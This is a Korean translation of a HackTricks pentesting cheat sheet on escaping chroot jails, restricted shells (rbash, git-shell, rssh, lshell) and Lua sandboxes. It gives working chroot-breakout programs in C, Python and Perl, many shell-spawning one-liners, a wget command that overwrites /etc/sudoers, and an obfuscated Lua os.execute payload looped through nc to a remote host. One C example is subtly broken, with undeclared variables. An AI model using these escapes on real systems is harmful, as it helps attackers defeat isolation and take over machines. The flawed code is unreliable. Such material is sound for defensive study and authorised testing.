# <span class="translation-source-anchor" id="escaping-from-jails"></span>감옥에서 탈출하기

{{#include ../../banners/hacktricks-training.md}}

## **GTFOBins**

**검색** [**https://gtfobins.github.io/**](https://gtfobins.github.io) **"Shell" 속성이 있는 바이너리를 실행할 수 있는지 확인하세요**

## <span class="translation-source-anchor" id="chroot-escapes"></span>chroot 탈출

[위키백과](https://en.wikipedia.org/wiki/Chroot#Limitations)에서: chroot 메커니즘은 의도적인 변조로부터 **보호하기 위한 것이** **아닙니다** . 여기서 변조 주체는 **root**와 같은 **권한이 있는 사용자**입니다. 대부분의 시스템에서 chroot 환경은 제대로 중첩되지 않으며, **충분한 권한이 있는 chroot 프로그램은 두 번째 chroot를 실행해 빠져나올 수 있습니다**.\
일반적으로 탈출하려면 chroot 내부에서 root 권한이 있어야 합니다.<sup>[[4]](#references)</sup>

> [!TIP]
> 다음과 같은 상황을 악용해 `chroot`에서 탈출할 수 있도록 [**chw00t**](https://github.com/earthquake/chw00t) **도구**가 만들어졌습니다.<sup>[[1]](#references)[[5]](#references)</sup>

### <span class="translation-source-anchor" id="root--cwd"></span>Root + 현재 작업 디렉터리

> [!WARNING]
> chroot 안에서 **root**라면 **새 chroot를** **만들어 탈출할 수 있습니다** . (Linux에서는) chroot 두 개가 공존할 수 없기 때문입니다. 따라서 폴더를 만든 뒤, 그 새 폴더에 **새 chroot를 만들고** **그 바깥에 있는 상태라면**, 이제 **새 chroot 바깥** , 즉 파일 시스템 안에 있게 됩니다.
>
> 일반적으로 chroot는 작업 디렉터리를 지정된 위치로 옮기지 않으므로, chroot를 만들더라도 그 바깥에 있을 수 있습니다.<sup>[[4]](#references)[[5]](#references)</sup>

일반적으로 chroot 감옥 안에서는 `chroot` 바이너리를 찾을 수 없지만, 바이너리를 **컴파일하고 업로드한 뒤 실행**할 수 있습니다:

<details>

<summary>C: break_chroot.c</summary>

```c
#include <sys/stat.h>
#include <stdlib.h>
#include <unistd.h>

//gcc break_chroot.c -o break_chroot

int main(void)
{
    mkdir("chroot-dir", 0755);
    chroot("chroot-dir");
    for(int i = 0; i < 1000; i++) {
        chdir("..");
    }
    chroot(".");
    system("/bin/bash");
}
```

</details>

<details>

<summary>Python</summary>

```python
#!/usr/bin/python
import os
os.mkdir("chroot-dir")
os.chroot("chroot-dir")
for i in range(1000):
    os.chdir("..")
os.chroot(".")
os.system("/bin/bash")
```

</details>

<details>

<summary>Perl</summary>

```perl
#!/usr/bin/perl
mkdir "chroot-dir";
chroot "chroot-dir";
foreach my $i (0..1000) {
    chdir ".."
}
chroot ".";
system("/bin/bash");
```

</details>

### <span class="translation-source-anchor" id="root--saved-fd"></span>Root + 저장된 파일 디스크립터

> [!WARNING]
> 앞의 경우와 비슷하지만, 이 경우에는 **공격자가 현재 디렉터리의 파일 디스크립터를 저장한 다음** **새 폴더에 chroot를 만듭니다**. 마지막으로, chroot **바깥**에 있는 해당 **FD**에 **접근**할 수 있으므로, 이를 이용해 **탈출합니다**.<sup>[[4]](#references)[[5]](#references)</sup>

<details>

<summary>C: break_chroot.c</summary>

```c
#include <sys/stat.h>
#include <stdlib.h>
#include <unistd.h>

//gcc break_chroot.c -o break_chroot

int main(void)
{
    mkdir("tmpdir", 0755);
    dir_fd = open(".", O_RDONLY);
    if(chroot("tmpdir")){
        perror("chroot");
    }
    fchdir(dir_fd);
    close(dir_fd);
    for(x = 0; x < 1000; x++) chdir("..");
    chroot(".");
}
```

</details>

### <span class="translation-source-anchor" id="root--fork--uds-unix-domain-sockets"></span>Root + Fork + UDS(유닉스 도메인 소켓)

> [!WARNING]
> FD는 유닉스 도메인 소켓을 통해 전달할 수 있으므로:
>
> - 자식 프로세스 생성(fork)
> - 부모 프로세스와 자식 프로세스가 통신할 수 있도록 UDS 생성
> - 다른 디렉터리에서 자식 프로세스로 chroot 실행
> - 부모 프로세스에서 새 자식 프로세스의 chroot 바깥에 있는 디렉터리의 FD를 생성합니다.
> - UDS를 사용해 해당 FD를 자식 프로세스에 전달합니다.
> - 자식 프로세스에서 해당 FD로 chdir하면 chroot 바깥에 있으므로 격리 환경을 탈출할 수 있습니다.<sup>[[5]](#references)[[6]](#references)</sup>

### <span class="translation-source-anchor" id="root--mount"></span>루트 + 마운트

> [!WARNING]
>
> - 루트 장치(/)를 chroot 내부의 디렉터리에 마운트합니다.
> - 해당 디렉터리로 chroot합니다.
>
> Linux에서 가능합니다.<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="root--proc"></span>루트 + /proc

> [!WARNING]
>
> - procfs가 아직 마운트되지 않았다면 chroot 내부의 디렉터리에 마운트합니다.
> - 다음과 같이 root/cwd 항목이 다른 PID를 찾습니다: /proc/1/root
> - 해당 항목으로 chroot합니다.<sup>[[4]](#references)[[5]](#references)[[7]](#references)</sup>

### <span class="translation-source-anchor" id="root--fork"></span>루트(?) + 포크

> [!WARNING]
>
> - 자식 프로세스를 생성하고 파일 시스템에서 더 깊은 다른 디렉터리로 chroot한 다음 해당 디렉터리로 이동합니다.
> - 부모 프로세스에서 자식 프로세스가 있는 디렉터리를 자식 프로세스의 chroot 이전 디렉터리로 옮깁니다.
> - 그러면 자식 프로세스는 자신이 chroot 바깥에 있다는 것을 알게 됩니다.<sup>[[5]](#references)</sup>

### ptrace

> [!WARNING]
>
> - 프로세스가 `ptrace`로 연결할 수 있는지는 자격 증명, 기능 및 Yama와 같은 활성화된 보안 모듈에 따라 달라집니다. 따라서 동일 사용자의 디버깅도 시스템 정책에 의해 제한될 수 있습니다.<sup>[[8]](#references)</sup>
> - 연결이 허용된다면 프로세스에 ptrace로 연결한 뒤 그 안에서 셸코드를 실행할 수 있습니다([이 예제 참고](../interesting-files-permissions/linux-capabilities.md#cap_sys_ptrace)).<sup>[[5]](#references)[[8]](#references)</sup>

## <span class="translation-source-anchor" id="bash-jails"></span>Bash 격리 환경

### <span class="translation-source-anchor" id="enumeration"></span>열거

격리 환경에 관한 정보를 확인합니다:

```bash
echo $0
echo $SHELL
echo $PATH
env
export
pwd
set -o
compgen -c | sort -u
enable -a
type -a bash sh rbash ssh vi vim less more man awk find tar zip git scp script 2>/dev/null
```

### <span class="translation-source-anchor" id="modify-path"></span>PATH 수정

PATH 환경 변수를 수정할 수 있는지 확인합니다.<sup>[[2]](#references)</sup>

```bash
echo $PATH #See the path of the executables that you can use
PATH=/usr/local/sbin:/usr/sbin:/sbin:/usr/local/bin:/usr/bin:/bin #Try to change the path
echo /home/* #List directory
```

### <span class="translation-source-anchor" id="using-vim"></span>vim 사용

Vim을 사용할 수 있다면 `shell` 옵션을 실행할 수 있는 셸로 설정하고 `:shell`을 호출하세요.<sup>[[10]](#references)</sup>

```bash
:set shell=/bin/sh
:shell
```

### <span class="translation-source-anchor" id="pagers-and-help-viewers"></span>페이지 뷰어와 도움말 뷰어

제한된 환경에서도 **페이지 뷰어**나 **도움말 뷰어**를 사용할 수 있는 경우가 많습니다. 보통 `PATH`를 다시 구성하려고 시도하는 것보다 이를 악용하는 편이 빠릅니다.

```bash
less /etc/hosts
!/bin/sh

man man
!/bin/sh

man '-H/bin/sh #' man
```

`git`을 사용할 수 있다면 `--paginate` 옵션으로 출력을 `less` 또는 `$PAGER`로 보낼 수 있습니다. 페이지 뷰어 탈출 방법을 사용할 수 있을 때 유용합니다.<sup>[[9]](#references)</sup>

```bash
PAGER='/bin/sh -c "exec sh 0<&1"' git -p help
# Or: git help config
# Then inside the pager: !/bin/sh
```

### <span class="translation-source-anchor" id="common-gtfobins-one-liners"></span>GTFOBins에서 흔히 쓰이는 한 줄 명령

사용할 수 있는 바이너리를 파악했다면, 먼저 예상 가능한 셸 실행 도구를 시험해 보세요:

```bash
awk 'BEGIN {system("/bin/sh")}'
find . -exec /bin/sh \; -quit
tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh
zip /tmp/zip.zip /etc/hosts -T --unzip-command='sh -c /bin/sh'
script /dev/null -c bash
ssh localhost /bin/sh
```

허용된 명령을 자유롭게 실행하는 대신 **인수만 삽입**할 수 있다면 **GTFOArgs**도 확인하세요.<sup>[[17]](#references)</sup>

### <span class="translation-source-anchor" id="create-script"></span>스크립트 만들기

내용이 _/bin/bash_ 인 실행 파일을 만들 수 있는지 확인하세요.

```bash
red /bin/bash
> w wx/path #Write /bin/bash in a writable and executable path
```

### <span class="translation-source-anchor" id="get-bash-from-ssh"></span>SSH를 통해 Bash 실행하기

SSH로 접속하는 경우, 제한된 로그인 셸 대신 서버에 **다른 프로그램**을 실행하도록 요청할 수 있는 경우가 많습니다.<sup>[[14]](#references)</sup>

```bash
ssh -t user@<IP> bash # Get directly an interactive shell
ssh user@<IP> -t "/bin/sh"
ssh user@<IP> -t "bash --noprofile -i"
ssh user@<IP> -t "() { :; }; sh -i "
```

`ssh`가 로컬에서 허용된 몇 안 되는 바이너리 중 하나라면, 이를 **GTFOBin**으로도 악용할 수 있다는 점을 기억하세요. `LocalCommand` 및 `ProxyCommand` 옵션은 로컬에 설정된 보조 명령을 실행합니다.<sup>[[14]](#references)[[15]](#references)</sup>

```bash
ssh localhost /bin/sh
ssh -o PermitLocalCommand=yes -o LocalCommand=/bin/sh localhost
ssh -o ProxyCommand=';/bin/sh 0<&2 1>&2' x
```

### <span class="translation-source-anchor" id="declare"></span>선언

Bash에서 nameref는 대입을 다른 변수로 전달하고, `BASH_CMDS`에 요소를 추가하면 해당 명령이 Bash의 내부 명령 해시 테이블에 추가됩니다.<sup>[[11]](#references)[[12]](#references)</sup>

```bash
declare -n PATH; export PATH=/bin;bash -i

BASH_CMDS[shell]=/bin/bash;shell -i
```

### Wget

Wget의 `-O` 옵션은 다운로드한 내용을 지정된 출력 파일에 씁니다. 해당 경로에 쓰기 권한이 있으면 `/etc/sudoers` 같은 파일을 덮어쓸 수 있습니다.<sup>[[13]](#references)</sup>

```bash
wget http://127.0.0.1:8080/sudoers -O /etc/sudoers
```

### <span class="translation-source-anchor" id="restricted-shell-wrappers-git-shell-rssh-lshell"></span>제한된 셸 래퍼(`git-shell`, `rssh`, `lshell`)

일부 환경에서는 일반 `rbash` 대신 `git-shell`, `rssh`, `lshell` 같은 **래퍼**로 진입합니다:

- `git-shell`은 서버 측 Git 명령과 `~/git-shell-commands/` 안에 있는 항목만 허용합니다. 해당 디렉터리가 있으면 `help`를 실행해 허용된 사용자 지정 작업을 확인하세요. 그곳에 **쓰기**가 가능하면 해당 디렉터리에 넣은 실행 파일을 사용할 수 있습니다.<sup>[[3]](#references)</sup>
- `rssh` / `lshell`은 일반적으로 `scp`, `sftp`, `rsync` 또는 Git 방식의 작업만 허용합니다. 이런 경우에는 먼저 **파일 쓰기 수단**에 집중하세요. 쓰기 가능한 위치에 `authorized_keys`, 셸 시작 파일 또는 보조 스크립트를 업로드한 뒤 `ssh -t ...`로 다시 접속하세요.
- 래퍼가 명령줄만 필터링한다면 사용할 수 있는 바이너리를 모두 확인한 다음 **GTFOBins / GTFOArgs**로 돌아가세요.

### <span class="translation-source-anchor" id="other-tricks"></span>그 밖의 요령

다음도 확인하세요:

- [**Fireshell Security - 제한된 Linux 셸 탈출 기법**](https://fireshellsecurity.team/restricted-linux-shell-escaping-techniques/)
- [**SANS - 제한된 Linux 셸 탈출하기**](https://www.sans.org/blog/escaping-restricted-linux-shells)
- [**GTFOBins**](https://gtfobins.org/)
- [**GTFOArgs**](https://gtfoargs.github.io/)

**다음 페이지도 흥미로울 수 있습니다:**

{{#ref}}
../linux-basics/bypass-linux-restrictions/
{{#endref}}

## <span class="translation-source-anchor" id="python-jails"></span>Python Jail

다음 페이지에서 Python jail 탈출 방법을 확인해 보세요:


{{#ref}}
../../generic-methodologies-and-resources/python/bypass-python-sandboxes/
{{#endref}}

## <span class="translation-source-anchor" id="lua-jails"></span>Lua Jail

이 페이지에서 Lua 내부에서 사용할 수 있는 전역 함수를 확인할 수 있습니다: [https://www.gammon.com.au/scripts/doc.php?general=lua_base](https://www.gammon.com.au/scripts/doc.php?general=lua_base).<sup>[[16]](#references)</sup>

표준 `load`, `string.char`, `os.execute` 함수가 사용 가능하다면 이 청크를 만들고 실행할 수 있습니다.<sup>[[16]](#references)</sup>

```bash
load(string.char(0x6f,0x73,0x2e,0x65,0x78,0x65,0x63,0x75,0x74,0x65,0x28,0x27,0x6c,0x73,0x27,0x29))()
```

점 표기법 대신 `rawget`을 사용해 테이블 함수를 가져올 수도 있습니다.<sup>[[16]](#references)</sup>

```bash
print(string.char(0x41, 0x42))
print(rawget(string, "char")(0x41, 0x42))
```

라이브러리 테이블을 열거하려면 `pairs`를 사용하세요.<sup>[[16]](#references)</sup>

```bash
for k,v in pairs(string) do print(k,v) end
```

`pairs`가 테이블 인덱스를 열거하는 순서는 지정되어 있지 않으므로, 특정 함수가 먼저 나온다고 가정하지 마세요. 특정 함수 하나를 실행해야 한다면, 여러 Lua 환경을 불러온 뒤 해당 라이브러리의 첫 번째 함수를 호출하는 무차별 대입 공격을 수행할 수 있습니다.<sup>[[16]](#references)</sup>

```bash
#In this scenario you could BF the victim that is generating a new lua environment
#for every interaction with the following line and when you are lucky
#the char function is going to be executed
for k,chr in pairs(string) do print(chr(0x6f,0x73,0x2e,0x65,0x78)) end

#This attack from a CTF can be used to try to chain the function execute from "os" library
#and "char" from string library, and the use both to execute a command
for i in seq 1000; do echo "for k1,chr in pairs(string) do for k2,exec in pairs(os) do print(k1,k2) print(exec(chr(0x6f,0x73,0x2e,0x65,0x78,0x65,0x63,0x75,0x74,0x65,0x28,0x27,0x6c,0x73,0x27,0x29))) break end break end" | nc 10.10.10.10 10006 | grep -A5 "Code: char"; done
```

**대화형 Lua 셸 얻기**: 제한된 Lua 셸 안에 있다면 `debug.debug()`를 호출해 새 Lua 셸(제한이 없기를 바라며)을 얻을 수 있습니다. 이 함수는 대화형 모드로 전환합니다.<sup>[[16]](#references)</sup>

```bash
debug.debug()
```

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [Chw00t: 다양한 Chroot 솔루션에서 탈출하는 방법 (Bucsay Balazs, DeepSec 발표 및 슬라이드)](https://www.youtube.com/watch?v=UO618TeyCWo)
- [2] [GNU Bash 참조 매뉴얼 – 제한된 셸](https://www.gnu.org/software/bash/manual/html_node/The-Restricted-Shell.html)
- [3] [git-shell – Git Documentation](https://git-scm.com/docs/git-shell)
- [4] [chroot(2) – Linux 매뉴얼 페이지](https://man7.org/linux/man-pages/man2/chroot.2.html)
- [5] [chw00t – chroot 탈출 도구](https://github.com/earthquake/chw00t)
- [6] [unix(7) – Linux 매뉴얼 페이지](https://man7.org/linux/man-pages/man7/unix.7.html)
- [7] [proc_pid_root(5) – Linux 매뉴얼 페이지](https://man7.org/linux/man-pages/man5/proc_pid_root.5.html)
- [8] [ptrace(2) – Linux 매뉴얼 페이지](https://man7.org/linux/man-pages/man2/ptrace.2.html)
- [9] [git – Git Documentation](https://git-scm.com/docs/git)
- [10] [:shell – Vim 문서](https://vimhelp.org/various.txt.html#%3Ashell)
- [11] [Bash 내장 명령 – GNU Bash 참조 설명서](https://www.gnu.org/software/bash/manual/html_node/Bash-Builtins.html)
- [12] [Bash 변수 – GNU Bash 참조 설명서](https://www.gnu.org/software/bash/manual/html_node/Bash-Variables.html)
- [13] [GNU Wget 설명서](https://www.gnu.org/software/wget/manual/wget.html)
- [14] [ssh(1) – OpenBSD 매뉴얼 페이지](https://man.openbsd.org/ssh)
- [15] [ssh_config(5) – OpenBSD 매뉴얼 페이지](https://man.openbsd.org/ssh_config)
- [16] [Lua 5.4 참조 설명서](https://www.lua.org/manual/5.4/manual.html)
- [17] [GTFOArgs: 인수 삽입 악용 벡터 목록](https://gtfoargs.github.io/)

{{#include ../../banners/hacktricks-training.md}}
